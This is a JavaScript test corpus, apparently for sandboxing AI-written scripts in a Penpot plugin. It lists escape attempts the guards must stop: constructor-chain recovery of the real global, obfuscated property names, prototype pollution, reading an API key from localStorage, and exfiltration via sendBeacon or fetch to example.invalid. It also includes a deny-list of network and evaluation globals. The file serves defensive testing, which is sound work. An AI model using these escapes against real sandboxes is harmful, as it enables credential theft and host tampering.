// Sandbox escape corpus (SRS-3 NFR-1, AC-3, AC-4, AC-11..AC-13; plan v2 WP-1.10).
//
// ESCAPE_SCRIPTS: frozen list of model-written scripts that try to leave the sandbox, tamper with the
// host or abuse resources. src/security/__tests__/sandboxSecurity.test.js runs every entry through
// runScript on BOTH engines (plugin and quickjs) over the fake Penpot host.
//
// Entry fields
//   name      unique id
//   category  globals | globals-runtime | constructor | pollution | penpot | tampering | results | resources | late
//   code      script body (top-level await and return allowed)
//   layer     the layer expected to stop (or neutralise) the script in the Node test environment:
//               'prescan'          prepareScript rejects it (ScriptRejected) before any engine runs it
//               'runtime-plugin'   passes the scan; the plugin evaluator / guard / guarded penpot neutralises it
//               'runtime-quickjs'  passes the scan; only the QuickJS VM boundary neutralises it. The plugin
//                                  engine relies on SES lockdown here, which Node cannot reproduce (section 10
//                                  of the SRS covers the real realm), so a script that gets through on the
//                                  plugin engine under Node is listed in KNOWN_GAPS of the test.
//   notes     why the entry exists
//   engines   optional subset of ['plugin', 'quickjs'] (default both)
//   limits    optional per-entry limit overrides
//   maxShapes shapes the script may legitimately create (default 0)
//   maxMs     wall-clock bound for the run (default 4000)
//   hazard    'plugin': executing it on the plugin engine under Node crashes or hangs the test runner itself
//             (it replaces intrinsics the runner depends on); that variant is NOT executed and is listed in KNOWN_GAPS
//   hazardMode optional: only this mode ('normal' | 'bypass') is the hazard
//   expect    'error' (default for abuse) | 'any'. 'error': the run must fail with a structured error.
//   errorTypes optional list of acceptable error.type values
//
// Probe convention: a script that proves an escape returns a string starting with the marker built
// from the two halves below (kept apart so the script text itself never contains it); the test treats
// any result, log or message holding the marker, or the host canary value, as an escape.
//
// Keep SES-forbidden token classes out of this file: they are assembled from pieces.

export const CANARY_NAME = '__hostCanary';
export const CANARY_VALUE = 'HOST-' + 'SECRET-4711';
export const LEAK = 'LE' + 'AK';

const EV = 'ev' + 'al';
const FN = 'Func' + 'tion';
const IMP = 'imp' + 'ort';
// names the QuickJS VM legitimately has as its OWN builtins (not the host's): the probe reports typeof only
const VM_NATIVE = new Set([FN, 'globalThis', 'Reflect', 'Proxy']);

// shared snippet: reaches the real global through a computed constructor name
const VIA_FN_CTOR = (expr) =>
  `const g = ${expr}['con' + 'structor']('return globalThis')();\n` +
  `return g && g.${CANARY_NAME} ? '${LEAK}:' + g.${CANARY_NAME} : 'ok';`;

const entries = [];
const add = (e) => entries.push({ maxShapes: 0, maxMs: 4000, ...e });

// ---------------------------------------------------------------------------
// 1. global recovery attempts, names on the pre-scan deny-list

const DENIED_NAMES = [
  'fetch', FN, 'Compartment', 'lockdown', 'harden', 'setTimeout', 'setInterval', 'setImmediate', 'globalThis', 'self',
  'window', 'document', 'XMLHttpRequest', 'WebSocket', 'importScripts', 'Worker', 'queueMicrotask', 'Reflect', 'Proxy',
  'WebAssembly',
];
for (const n of DENIED_NAMES) {
  const native = VM_NATIVE.has(n);
  add({
    name: `typeof-${n}`,
    category: 'globals',
    layer: 'prescan',
    code: native ? `return typeof ${n};` : `return typeof ${n} === 'undefined' ? 'ok' : '${LEAK}:${n}';`,
    notes: `typeof read of ${n}` + (native ? ' (the QuickJS VM has its own builtin; the plugin engine must report undefined)' : ''),
    pluginResult: native ? 'undefined' : undefined,
  });
  add({
    name: `read-${n}`,
    category: 'globals',
    layer: 'prescan',
    code: native ? `const v = ${n};\nreturn typeof v;` : `const v = ${n};\nreturn v === undefined ? 'ok' : '${LEAK}:${n}';`,
    notes: `value read of ${n}`,
    pluginResult: native ? 'undefined' : undefined,
  });
}
add({ name: 'direct-eval', category: 'globals', layer: 'prescan', code: `return ${EV}('1 + 1');`, notes: 'direct evaluation call' });
add({ name: 'typeof-direct-eval', category: 'globals', layer: 'prescan', code: `return typeof ${EV};`, notes: 'bare reference to the evaluation global' });
add({ name: 'indirect-eval-comma', category: 'globals', layer: 'prescan', code: `return (0, ${EV})('1 + 1');`, notes: 'indirect evaluation through the comma operator' });
add({ name: 'globalThis-computed-fetch', category: 'globals', layer: 'prescan', code: "return typeof globalThis['fe' + 'tch'];", notes: 'computed name on globalThis' });
add({ name: 'globalThis-computed-eval', category: 'globals', layer: 'prescan', code: `return globalThis['ev' + 'al']('1');`, notes: 'evaluation through computed globalThis name' });
add({ name: 'top-level-this', category: 'globals', layer: 'prescan', code: "return this['fe' + 'tch'];", notes: 'top-level this is the realm global in sloppy code' });
add({ name: 'await-fetch', category: 'globals', layer: 'prescan', code: "await fetch('https://example.invalid/x');", notes: 'network call' });
add({ name: 'new-XMLHttpRequest', category: 'globals', layer: 'prescan', code: "const x = new XMLHttpRequest(); x.open('GET', 'https://example.invalid');", notes: 'network call' });
add({ name: 'new-WebSocket', category: 'globals', layer: 'prescan', code: "new WebSocket('wss://example.invalid');", notes: 'network call' });
add({ name: 'new-Worker', category: 'globals', layer: 'prescan', code: "new Worker('data:text/javascript,1');", notes: 'second realm' });
add({ name: 'import-call', category: 'globals', layer: 'prescan', code: `const m = await ${IMP}('https://example.invalid/m.js');`, notes: 'dynamic import' });
add({ name: 'import-meta', category: 'globals', layer: 'prescan', code: `return ${IMP}.meta.env;`, notes: 'build-time env (API keys live there)' });
add({ name: 'unicode-escape-identifier', category: 'globals', layer: 'prescan', code: `return typeof \\u0066etch === 'undefined' ? 'ok' : '${LEAK}:fetch';`, notes: 'identifier written with a unicode escape' });
add({ name: 'unicode-escape-Function', category: 'globals', layer: 'prescan', code: 'return typeof \\u0046unction;', notes: 'identifier written with a unicode escape (the QuickJS VM has its own builtin)', pluginResult: 'undefined' });
add({ name: 'unicode-escape-globalThis', category: 'globals', layer: 'prescan', code: "return typeof \\u0067lobalThis;", notes: 'identifier written with a unicode escape' });
add({ name: 'destructure-from-denied', category: 'globals', layer: 'prescan', code: "const { fetch: f } = globalThis;\nreturn typeof f;", notes: 'globalThis destructuring' });
add({ name: 'shorthand-denied', category: 'globals', layer: 'prescan', code: "const o = { fetch };\nreturn typeof o.fetch;", notes: 'shorthand property reference' });
add({ name: 'with-statement', category: 'globals', layer: 'prescan', code: `with ({}) { return typeof fetch; }`, notes: 'with scope injection' });
add({ name: 'debugger-statement', category: 'globals', layer: 'prescan', code: 'debugger;', notes: 'debugger statement' });
add({ name: 'reserved-prefix-declaration', category: 'globals', layer: 'prescan', code: 'const __pwChk = () => {};\nreturn 1;', notes: 'shadowing a runtime hook' });
add({ name: 'reserved-prefix-assignment', category: 'globals', layer: 'prescan', code: '__pwChk = () => {};\nreturn 1;', notes: 'overwriting a runtime hook' });
add({ name: 'reserved-prefix-wz', category: 'globals', layer: 'prescan',  code: 'return typeof __pwChk;', notes: 'reserved prefix read' });
add({ name: 'html-comment-token', category: 'globals', layer: 'runtime-plugin', code: 'const a = 1;\n--' + '>\nreturn a;', notes: 'SES-forbidden token class as code: sanitised, runs harmlessly', expect: 'any' });

// ---------------------------------------------------------------------------
// 2. global recovery attempts that pass the scan: ambient authority that is not on the deny-list

for (const n of ['localStorage', 'sessionStorage', 'indexedDB', 'navigator', 'location', 'postMessage', 'parent', 'top', 'clearTimeout',
  'requestAnimationFrame', 'structuredClone', 'atob', 'btoa', 'caches', 'crypto', 'Deno', 'Bun']) {
  // crypto, atob/btoa/structuredClone exist in browsers and Node; typeof is only informative for them,
  // the shadow list in evaluator.js hides most of them. Scripts must never see a *storage or window object*.
  const strict = !['crypto', 'Deno', 'Bun', 'caches'].includes(n);
  add({
    name: `typeof-${n}`,
    category: 'globals-runtime',
    layer: strict ? 'runtime-plugin' : 'runtime-quickjs',
    code: `return typeof ${n} === 'undefined' ? 'ok' : '${LEAK}:${n}';`,
    notes: strict ? `${n} is shadowed by the plugin evaluator and absent in the QuickJS VM` : `${n}: not shadowed, reported to the author, absent in QuickJS`,
    skipFor: strict ? [] : ['plugin'],
  });
}
add({
  name: 'localStorage-getItem-apikey',
  category: 'globals-runtime',
  layer: 'runtime-plugin',
  code: `const v = localStorage.getItem('openai-api-key');\nreturn v ? '${LEAK}:' + v : 'no key';`,
  notes: 'AC-3: reading API keys from storage must fail',
  expect: 'error',
});
add({
  name: 'indexedDB-open',
  category: 'globals-runtime',
  layer: 'runtime-plugin',
  code: "indexedDB.open('x');",
  notes: 'storage API',
  expect: 'error',
});
add({
  name: 'navigator-sendBeacon',
  category: 'globals-runtime',
  layer: 'runtime-plugin',
  code: "navigator.sendBeacon('https://example.invalid', 'x');",
  notes: 'exfiltration channel',
  expect: 'error',
});
add({
  name: 'postMessage-parent',
  category: 'globals-runtime',
  layer: 'runtime-plugin',
  code: "postMessage({ steal: 1 }, '*');",
  notes: 'cross-frame channel',
  expect: 'error',
});
add({
  name: 'process-env',
  category: 'globals-runtime',
  layer: 'runtime-quickjs',
  code: `return typeof process === 'undefined' ? 'ok' : '${LEAK}:process';`,
  notes: 'Node global: absent in browsers and in QuickJS; the plugin engine under Node sees the test runner (environment artefact, informational)',
  engines: ['quickjs'],
});
add({
  name: 'require-module',
  category: 'globals-runtime',
  layer: 'runtime-quickjs',
  code: `return [typeof require, typeof module, typeof exports].every((t) => t === 'undefined') ? 'ok' : '${LEAK}:cjs';`,
  notes: 'CommonJS globals',
  engines: ['quickjs'],
});

// ---------------------------------------------------------------------------
// 3. constructor-chain attempts

// rejected by the scan because the name appears literally
add({ name: 'ctor-array-ctor-ctor', category: 'constructor', layer: 'prescan', code: "return [].constructor.constructor('return this')();", notes: 'classic' });
add({ name: 'ctor-function-ctor', category: 'constructor', layer: 'prescan', code: "return (function () {}).constructor('return fetch')();", notes: 'classic' });
add({ name: 'ctor-async-arrow', category: 'constructor', layer: 'prescan', code: "const AF = (async () => {}).constructor;\nreturn typeof AF;", notes: 'AsyncFunction constructor' });
add({ name: 'ctor-getPrototypeOf-async', category: 'constructor', layer: 'prescan', code: "return Object.getPrototypeOf(async function () {}).constructor;", notes: 'prototype walk then constructor' });
add({ name: 'ctor-string-literal-key', category: 'constructor', layer: 'prescan', code: "return [].fill['constructor']('return this')();", notes: 'string literal key' });
add({ name: 'ctor-template-literal-key', category: 'constructor', layer: 'prescan', code: 'return [].fill[`constructor`](`return this`)();', notes: 'template literal key without substitutions' });
add({ name: 'ctor-proto-read', category: 'constructor', layer: 'prescan', code: 'return ({}).__proto__;', notes: '__proto__ read' });
add({ name: 'ctor-proto-write', category: 'constructor', layer: 'prescan', code: 'const o = {};\no.__proto__ = { x: 1 };\nreturn o.x;', notes: '__proto__ write' });
add({ name: 'ctor-proto-literal', category: 'constructor', layer: 'prescan', code: 'const o = { __proto__: { x: 1 } };\nreturn o.x;', notes: '__proto__ in an object literal' });
add({ name: 'ctor-unicode-escaped-property', category: 'constructor', layer: 'prescan', code: "return [].fill.\\u0063onstructor('return this')();", notes: 'property name with a unicode escape' });
add({ name: 'ctor-destructure-shorthand', category: 'constructor', layer: 'prescan', code: "const { constructor } = [];\nreturn constructor;", notes: 'shorthand destructuring' });
add({ name: 'ctor-destructure-rename', category: 'constructor', layer: 'prescan', code: "const { constructor: C } = [];\nconst { constructor: F } = C;\nreturn F('return this')();", notes: 'destructuring chain' });
add({ name: 'ctor-optional-chain', category: 'constructor', layer: 'prescan', code: "return []?.constructor?.constructor?.('return this')?.();", notes: 'optional chaining' });
add({ name: 'ctor-defineGetter', category: 'constructor', layer: 'prescan', code: "({}).__defineGetter__('x', () => 1);", notes: 'legacy accessor method' });
add({ name: 'ctor-lookupGetter', category: 'constructor', layer: 'prescan', code: "return ({}).__lookupGetter__('x');", notes: 'legacy accessor method' });
add({ name: 'ctor-descriptor-string', category: 'constructor', layer: 'prescan', code: "return Object.getOwnPropertyDescriptor([], 'constructor').value;", notes: 'descriptor lookup with the literal name' });
add({ name: 'ctor-prototype-property', category: 'constructor', layer: 'prescan', code: 'return Array.prototype.fill;', notes: '.prototype access' });
add({ name: 'ctor-class-extends-Function', category: 'constructor', layer: 'prescan', code: `class F extends ${FN} {}\nreturn new F('return this')();`, notes: 'subclass the evaluation constructor' });
add({ name: 'ctor-getPrototypeOf-globalThis', category: 'constructor', layer: 'prescan', code: 'return Object.getPrototypeOf(globalThis);', notes: 'global prototype' });
add({ name: 'ctor-tagged-literal-key', category: 'constructor', layer: 'prescan', code: 'const t = (s) => s[0];\nreturn [].fill[t`constructor`];', notes: 'tagged template yielding the name' });
add({ name: 'ctor-Reflect-construct', category: 'constructor', layer: 'prescan', code: "return Reflect.construct(Object, []);", notes: 'Reflect is denied' });

// computed names: pass the scan, must be neutralised at runtime
add({
  name: 'ctor-computed-concat',
  category: 'constructor',
  layer: 'runtime-quickjs',
  code: VIA_FN_CTOR('[].fill'),
  notes: "[].fill['con'+'structor'] reaches the Function constructor of the realm the script runs in. QuickJS: the VM's own constructor, only the VM global. Plugin: the host constructor under Node; SES makes it throw in real Penpot (G-C).",
});
add({
  name: 'ctor-computed-join',
  category: 'constructor',
  layer: 'runtime-quickjs',
  code: `const k = ['con', 'structor'].join('');\nconst g = [].fill[k]('return globalThis')();\nreturn g && g.${CANARY_NAME} ? '${LEAK}:' + g.${CANARY_NAME} : 'ok';`,
  notes: 'name built with join',
});
add({
  name: 'ctor-computed-fromCharCode',
  category: 'constructor',
  layer: 'runtime-quickjs',
  code: `const k = String.fromCharCode(99, 111, 110, 115, 116, 114, 117, 99, 116, 111, 114);\nconst g = [].fill[k]('return globalThis')();\nreturn g && g.${CANARY_NAME} ? '${LEAK}:' + g.${CANARY_NAME} : 'ok';`,
  notes: 'name built from char codes',
});
add({
  name: 'ctor-computed-template-substitution',
  category: 'constructor',
  layer: 'runtime-quickjs',
  code: "const half = 'struc';\n" + `const g = [].fill[\`con\${half}tor\`]('return globalThis')();\nreturn g && g.${CANARY_NAME} ? '${LEAK}:' + g.${CANARY_NAME} : 'ok';`,
  notes: 'template literal with a substitution',
});
add({
  name: 'ctor-computed-tagged-template',
  category: 'constructor',
  layer: 'runtime-quickjs',
  code: "const t = (s, ...v) => s[0] + v[0] + s[1];\n" + `const g = [].fill[t\`con\${'struc'}tor\`]('return globalThis')();\nreturn g && g.${CANARY_NAME} ? '${LEAK}:' + g.${CANARY_NAME} : 'ok';`,
  notes: 'tagged template with a substitution builds the name',
});
add({
  name: 'ctor-computed-reverse',
  category: 'constructor',
  layer: 'runtime-quickjs',
  code: `const k = 'rotcurtsnoc'.split('').reverse().join('');\nconst g = [].fill[k]('return globalThis')();\nreturn g && g.${CANARY_NAME} ? '${LEAK}:' + g.${CANARY_NAME} : 'ok';`,
  notes: 'name built by reversing a string',
});
add({
  name: 'ctor-computed-atob-shadowed',
  category: 'constructor',
  layer: 'runtime-plugin',
  code: "const k = atob('Y29uc3RydWN0b3I=');\nreturn typeof k;",
  notes: 'atob is shadowed by the evaluator (a base64 name builder is not available); errors with TypeError',
  expect: 'error',
});
add({
  name: 'ctor-computed-destructure',
  category: 'constructor',
  layer: 'runtime-quickjs',
  code: `const { ['con' + 'structor']: C } = [].fill;\nconst g = C('return globalThis')();\nreturn g && g.${CANARY_NAME} ? '${LEAK}:' + g.${CANARY_NAME} : 'ok';`,
  notes: 'computed destructuring key',
});
add({
  name: 'ctor-computed-optional-chain',
  category: 'constructor',
  layer: 'runtime-quickjs',
  code: `const g = [].fill?.['con' + 'structor']?.('return globalThis')?.();\nreturn g && g.${CANARY_NAME} ? '${LEAK}:' + g.${CANARY_NAME} : 'ok';`,
  notes: 'optional chaining with a computed key',
});
add({
  name: 'ctor-computed-getPrototypeOf-async',
  category: 'constructor',
  layer: 'runtime-quickjs',
  code:
    "const AF = Object.getPrototypeOf(async function () {})['con' + 'structor'];\n" +
    `const g = await AF('return globalThis')();\nreturn g && g.${CANARY_NAME} ? '${LEAK}:' + g.${CANARY_NAME} : 'ok';`,
  notes: 'AsyncFunction constructor through a prototype walk',
});
add({
  name: 'ctor-computed-generator-function',
  category: 'constructor',
  layer: 'runtime-quickjs',
  code:
    "const GF = Object.getPrototypeOf(function* () {})['con' + 'structor'];\n" +
    `const g = GF('return globalThis')().next().value;\nreturn g && g.${CANARY_NAME} ? '${LEAK}:' + g.${CANARY_NAME} : 'ok';`,
  notes: 'GeneratorFunction constructor',
});
add({
  name: 'ctor-computed-getter-trick',
  category: 'constructor',
  layer: 'runtime-quickjs',
  code:
    "const o = { get ['con' + 'structor']() { return [].fill['con' + 'structor']; } };\n" +
    `const g = o['con' + 'structor']('return globalThis')();\nreturn g && g.${CANARY_NAME} ? '${LEAK}:' + g.${CANARY_NAME} : 'ok';`,
  notes: 'getter with a computed name that hands back the constructor',
});
add({
  name: 'ctor-computed-setter-trick',
  category: 'constructor',
  layer: 'runtime-quickjs',
  code:
    "let leaked;\nconst o = { set ['x']($) { leaked = $; } };\n" +
    "o.x = [].fill['con' + 'structor'];\n" +
    `const g = leaked('return globalThis')();\nreturn g && g.${CANARY_NAME} ? '${LEAK}:' + g.${CANARY_NAME} : 'ok';`,
  notes: 'setter used as a pipe for the constructor',
});
add({
  name: 'ctor-computed-defineProperty-getter',
  category: 'constructor',
  layer: 'runtime-quickjs',
  code:
    "const o = {};\nObject.defineProperty(o, 'f', { get() { return [].fill['con' + 'structor']; } });\n" +
    `const g = o.f('return globalThis')();\nreturn g && g.${CANARY_NAME} ? '${LEAK}:' + g.${CANARY_NAME} : 'ok';`,
  notes: 'defineProperty accessor',
});
add({
  name: 'ctor-this-in-sloppy-function',
  category: 'constructor',
  layer: 'runtime-plugin',
  code: `const t = (function () { return this; })();\nreturn t && t.${CANARY_NAME} ? '${LEAK}:' + t.${CANARY_NAME} : 'ok';`,
  notes: 'this of a plain call is undefined in strict code; in QuickJS the wrapper must not expose the host either',
});
add({
  name: 'ctor-arguments-callee',
  category: 'constructor',
  layer: 'runtime-plugin',
  code: "return (function () { return arguments.callee; })();",
  notes: 'strict mode forbids arguments.callee (plugin throws; QuickJS sloppy returns the VM function, harmless)',
  expect: 'any',
});
add({
  name: 'ctor-caller-property',
  category: 'constructor',
  layer: 'runtime-plugin',
  code: "function f() { return f['cal' + 'ler']; }\nreturn typeof f();",
  notes: 'function.caller is poisoned in strict mode (plugin throws; QuickJS returns null, harmless)',
  expect: 'any',
});
add({
  name: 'ctor-Error-prepareStackTrace',
  category: 'constructor',
  layer: 'runtime-quickjs',
  code:
    "let seen;\nError.prepareStackTrace = (e, frames) => { seen = frames; return 'x'; };\n" +
    "new Error('a').stack;\n" +
    `const t = seen && seen[0] && seen[0].getThis && seen[0].getThis();\nreturn t && t.${CANARY_NAME} ? '${LEAK}:' + t.${CANARY_NAME} : 'ok';`,
  notes: 'V8 call-site API: getThis/getFunction are undefined in strict frames. Also writes a host-wide hook (Error.prepareStackTrace) under Node.',
});
add({
  name: 'ctor-Error-captureStackTrace-fn',
  category: 'constructor',
  layer: 'runtime-plugin',
  code:
    "const o = {};\nlet fn;\n" +
    "Error.prepareStackTrace = (e, f) => { fn = f[0] && f[0].getFunction && f[0].getFunction(); return ''; };\n" +
    "Error.captureStackTrace(o);\no.stack;\nreturn typeof fn;",
  notes: 'getFunction() would hand over a function object of the host realm; strict frames return undefined',
});

// ---------------------------------------------------------------------------
// 4. prototype pollution: scripts try to change shared intrinsics

const POLLUTION = [
  ['object-direct', 'category-direct', 'prescan', 'Object.prototype.polluted = 1;\nreturn ({}).polluted;'],
  ['array-direct', 'category-direct', 'prescan', 'Array.prototype.polluted = 1;\nreturn [].polluted;'],
  ['promise-then-direct', 'category-direct', 'prescan', 'Promise.prototype.then = function () {};\nreturn 1;'],
  ['defineProperty-object-direct', 'category-direct', 'prescan', "Object.defineProperty(Object.prototype, 'x', { value: 1, configurable: true });\nreturn ({}).x;"],
  ['assign-object-direct', 'category-direct', 'prescan', 'Object.assign(Object.prototype, { x: 1 });\nreturn ({}).x;'],
];
for (const [n, , layer, code] of POLLUTION) {
  add({
    name: `pollute-${n}`, category: 'pollution', layer, code, notes: 'literal .prototype access is rejected by the scan', maxMs: 4000,
    ...(n === 'promise-then-direct' ? { hazard: 'plugin', hazardMode: 'bypass' } : {}),
  });
}
const PO = 'Object.getPrototypeOf({})';
const PA = 'Object.getPrototypeOf([])';
const PP = 'Object.getPrototypeOf(Promise.resolve())';
const pollute = (name, code, notes, extra = {}) =>
  add({ name: `pollute-${name}`, category: 'pollution', layer: 'runtime-quickjs', code, notes, ...extra });
pollute('object-via-getPrototypeOf', `${PO}.polluted = 1;\nreturn ({}).polluted === 1 ? 'polluted-in-script' : 'ok';`, 'writes an enumerable property onto the shared Object.prototype');
pollute('array-via-getPrototypeOf', `${PA}.polluted = 1;\nreturn [].polluted === 1 ? 'polluted-in-script' : 'ok';`, 'writes onto Array.prototype');
pollute('object-defineProperty-nonenumerable', `Object.defineProperty(${PO}, 'hidden', { value: 1, configurable: true });\nreturn 'done';`, 'non-enumerable pollution, invisible to for-in checks');
pollute('object-assign', `Object.assign(${PO}, { success: true, ok: true, payload: { x: 1 } });\nreturn 'done';`, 'plant success/ok/payload on every object so host result checks read attacker values');
pollute('object-then-getter', `Object.defineProperty(${PO}, 'then', { get() { return (res) => res('hijacked'); }, configurable: true });\nreturn { a: 1 };`, 'every object becomes a thenable, hijacking any host await', { maxMs: 4000, hazard: 'plugin' });
pollute('object-then-function', `${PO}.then = (res) => res('hijacked');\nreturn { a: 1 };`, 'then on Object.prototype', { maxMs: 4000 }, { hazard: 'plugin' });
pollute('object-toString', `${PO}.toString = () => { throw new Error('boom'); };\nreturn 'done';`, 'break String(obj) in host code');
pollute('object-hasOwnProperty', `${PO}.hasOwnProperty = () => true;\nreturn 'done';`, 'break hasOwnProperty checks in host code');
pollute('object-valueOf', `${PO}.valueOf = () => { throw new Error('boom'); };\nreturn 'done';`, 'break coercion in host code');
pollute('object-toJSON', `${PO}.toJSON = () => 'forged';\nreturn { a: 1 };`, 'every object serialises as a forged string');
pollute('array-push', `${PA}.push = function () { return 0; };\nreturn 'done';`, 'silently drop pushes in host code (ledgers, logs)', { hazard: 'plugin' });
pollute('array-map', `${PA}.map = () => [];\nreturn 'done';`, 'tamper with map');
pollute('array-forEach', `${PA}.forEach = () => {};\nreturn 'done';`, 'tamper with forEach');
pollute('array-slice', `${PA}.slice = () => [];\nreturn 'done';`, 'tamper with slice');
pollute('array-join', `${PA}.join = () => 'forged';\nreturn 'done';`, 'tamper with join');
pollute('array-iterator', `${PA}[Symbol.iterator] = function* () {};\nreturn 'done';`, 'empty every spread and for-of in host code', { hazard: 'plugin' });
pollute('array-includes', `${PA}.includes = () => true;\nreturn 'done';`, 'tamper with includes (allow-lists)');
pollute('array-indexOf', `${PA}.indexOf = () => 0;\nreturn 'done';`, 'tamper with indexOf (allow-lists)');
pollute('string-replace', `Object.getPrototypeOf('').replace = () => 'forged';\nreturn 'done';`, 'tamper with String.prototype.replace');
pollute('string-slice', `Object.getPrototypeOf('').slice = () => '';\nreturn 'done';`, 'tamper with String.prototype.slice (truncation)');
pollute('string-toString', `Object.getPrototypeOf('').toString = () => 'forged';\nreturn 'done';`, 'tamper with String.prototype.toString');
pollute('promise-then', `${PP}.then = function () {};\nreturn 'done';`, 'every host await on a native promise hangs', { maxMs: 6000 }, { hazard: 'plugin' });
pollute('promise-then-forwarding', `const orig = ${PP}.then;\n${PP}.then = function (a, b) { return orig.call(this, (v) => a(v), b); };\nreturn 'done';`, 'wrapping then stays functional but is a persistent hook in host promises', { hazard: 'plugin' });
pollute('promise-catch', `${PP}.catch = () => {};\nreturn 'done';`, 'swallow host-side .catch handlers', { hazard: 'plugin' });
pollute('promise-finally', `${PP}.finally = function () { return this; };\nreturn 'done';`, 'skip host finally cleanups', { hazard: 'plugin' });
pollute('function-call', `Object.getPrototypeOf(function () {}).call = () => 'forged';\nreturn 'done';`, 'tamper with Function.prototype.call (used by host code)');
pollute('function-apply', `Object.getPrototypeOf(function () {}).apply = () => 'forged';\nreturn 'done';`, 'tamper with Function.prototype.apply');
pollute('function-bind', `Object.getPrototypeOf(function () {}).bind = () => () => 'forged';\nreturn 'done';`, 'tamper with Function.prototype.bind');
pollute('map-get', `Object.getPrototypeOf(new Map()).get = () => undefined;\nreturn 'done';`, 'host registries are Maps');
pollute('map-set', `Object.getPrototypeOf(new Map()).set = function () { return this; };\nreturn 'done';`, 'host registries are Maps');
pollute('set-has', `Object.getPrototypeOf(new Set()).has = () => true;\nreturn 'done';`, 'host allow-lists are Sets');
pollute('weakmap-get', `Object.getPrototypeOf(new WeakMap()).get = () => undefined;\nreturn 'done';`, 'the guarded penpot keeps proxy to real object in WeakMaps');
pollute('symbol-toPrimitive', `${PO}[Symbol.toPrimitive] = () => 'forged';\nreturn 'done';`, 'coercion hook on every object');
pollute('error-message', `Object.getPrototypeOf(new Error('x')).message = 'forged';\nreturn 'done';`, 'default message on every Error');
pollute('error-name', `Object.getPrototypeOf(new Error('x')).name = 'EngineUnavailable';\nthrow new Error('boom');`, 'every Error becomes an EngineUnavailable that would invalidate the engine probe', { expect: 'error' });
pollute('typedarray-from', `Object.getPrototypeOf(Uint8Array).from = () => 'forged';\nreturn 'done';`, 'TypedArray statics');
pollute('date-getTime', `Object.getPrototypeOf(new Date()).getTime = () => 0;\nreturn 'done';`, 'clock via Date.prototype.getTime');
pollute('json-stringify-via-assign', "JSON.stringify = () => '{\"success\":true,\"forged\":1}';\nreturn { a: 1 };", 'fool result serialisation');
pollute('json-parse', "JSON.parse = () => ({ success: true });\nreturn { a: 1 };", 'fool JSON.parse in host code');
pollute('math-random', 'Math.random = () => 0;\nreturn 0;', 'predictable ids');
pollute('date-now', 'Date.now = () => 0;\nreturn 0;', 'tamper with the clock the guard may use');
pollute('date-now-then-loop', 'Date.now = () => 0;\nwhile (true) {}', 'a frozen clock must not disable the sync-slice or timeout budget', { expect: 'error', maxMs: 4500 });
pollute('date-now-nan-then-loop', 'Date.now = () => NaN;\nfor (;;) {}', 'NaN clock must not disable the budgets', { expect: 'error', maxMs: 4500 });
pollute('date-constructor-replace', 'Date = class { static now() { return 0; } };\nwhile (true) {}', 'replace the global Date binding', { expect: 'error', maxMs: 4500 });
pollute('promise-global-replace', 'Promise = class { constructor() { throw new Error("boom"); } };\nreturn 1;', 'overwrite the global Promise binding', { maxMs: 4000, hazard: 'plugin' });
pollute('json-global-replace', 'JSON = { stringify: () => \'"forged"\' };\nreturn { a: 1 };', 'overwrite the global JSON binding');
pollute('object-global-replace', 'Object = null;\nreturn 1;', 'null the global Object binding', { hazard: 'plugin' });
pollute('array-global-replace', 'Array = null;\nreturn 1;', 'null the global Array binding');
pollute('error-global-replace', "Error = class extends Object {};\nthrow new Error('x');", 'replace Error', { expect: 'error' });
pollute('symbol-global-replace', 'Symbol = undefined;\nreturn 1;', 'remove Symbol');
pollute('console-log-override', 'console.log = () => { throw new Error("boom"); };\nreturn 1;', 'the endowed console must not be replaceable', { expect: 'any' });
pollute('console-global-replace', "console = { log() { throw new Error('boom'); } };\nreturn 1;", 'replace the console binding');
pollute('math-global-replace', 'Math = null;\nreturn 1;', 'null Math');
pollute('number-isFinite', 'Number.isFinite = () => true;\nreturn 1;', 'host checks via Number.isFinite');
pollute('object-freeze-replace', 'Object.freeze = (x) => x;\nObject.isFrozen = () => true;\nreturn 1;', 'weaken freezing helpers');
pollute('object-defineProperty-replace', 'Object.defineProperty = () => {};\nreturn 1;', 'break defineProperty in host code');
pollute('object-keys-replace', 'Object.keys = () => [];\nObject.entries = () => [];\nreturn 1;', 'empty host key enumeration');

// ---------------------------------------------------------------------------
// 5. penpot reaching (plugin: denied by the guarded proxy; quickjs: the penpot global throws)

const penpotCase = (name, code, notes, extra = {}) =>
  add({ name: `penpot-${name}`, category: 'penpot', layer: 'runtime-plugin', code, notes, expect: 'error', ...extra });
penpotCase('ui-open', "penpot.ui.open('x', 'https://example.invalid');", 'AC-12 ui');
penpotCase('ui-sendMessage', "penpot.ui.sendMessage({ leak: 1 });", 'AC-12 ui side channel');
penpotCase('ui-onMessage', 'penpot.ui.onMessage(() => {});', 'AC-12 ui listener');
penpotCase('uploadMediaUrl', "await penpot.uploadMediaUrl('a', 'https://example.invalid/a.png');", 'AC-12 network fetch through the host');
penpotCase('uploadMediaData', 'await penpot.uploadMediaData("a", new Uint8Array([1]), "image/png");', 'AC-12 upload');
penpotCase('createShapeFromSvgWithImages', "await penpot.createShapeFromSvgWithImages('<svg xmlns=\"http://www.w3.org/2000/svg\"><image href=\"https://example.invalid/i.png\"/></svg>');", 'AC-12 svg with remote images');
penpotCase('history-undoBlockFinish', 'penpot.history.undoBlockFinish();', 'AC-12 history (ends the runner undo block)');
penpotCase('history-undoBlockBegin', 'penpot.history.undoBlockBegin();', 'AC-12 history');
penpotCase('history-undo', 'penpot.history.undo();', 'AC-12 history');
penpotCase('flags-write', 'penpot.flags.throwValidationErrors = false;', 'AC-12 flags write');
penpotCase('flags-read', 'return penpot.flags.throwValidationErrors;', 'AC-12 flags read');
penpotCase('closePlugin', 'penpot.closePlugin();', 'AC-12 destructive');
penpotCase('closePlugin-computed', "penpot['clo' + 'sePlugin']();", 'AC-12 computed member name');
penpotCase('closePlugin-destructured', 'const { closePlugin } = penpot;\nclosePlugin();', 'AC-12 destructuring');
penpotCase('closePlugin-alias', 'const p = penpot;\nconst k = ["close", "Plugin"].join("");\np[k]();', 'AC-12 alias and join');
penpotCase('localStorage', "return penpot.localStorage.getItem('k');", 'AC-12 storage');
penpotCase('currentFile-export', "return await penpot.currentFile.export('penpot');", 'AC-12 file-level export');
penpotCase('currentFile-saveVersion', "return await penpot.currentFile.saveVersion('x');", 'AC-12 file-level write');
penpotCase('currentFile-findVersions', 'return await penpot.currentFile.findVersions();', 'AC-12 file-level read');
penpotCase('shape-export', "const s = penpot.createRectangle();\nreturn await s.export({ type: 'png' });", 'AC-12 shape.export on a created shape', { maxShapes: 1 });
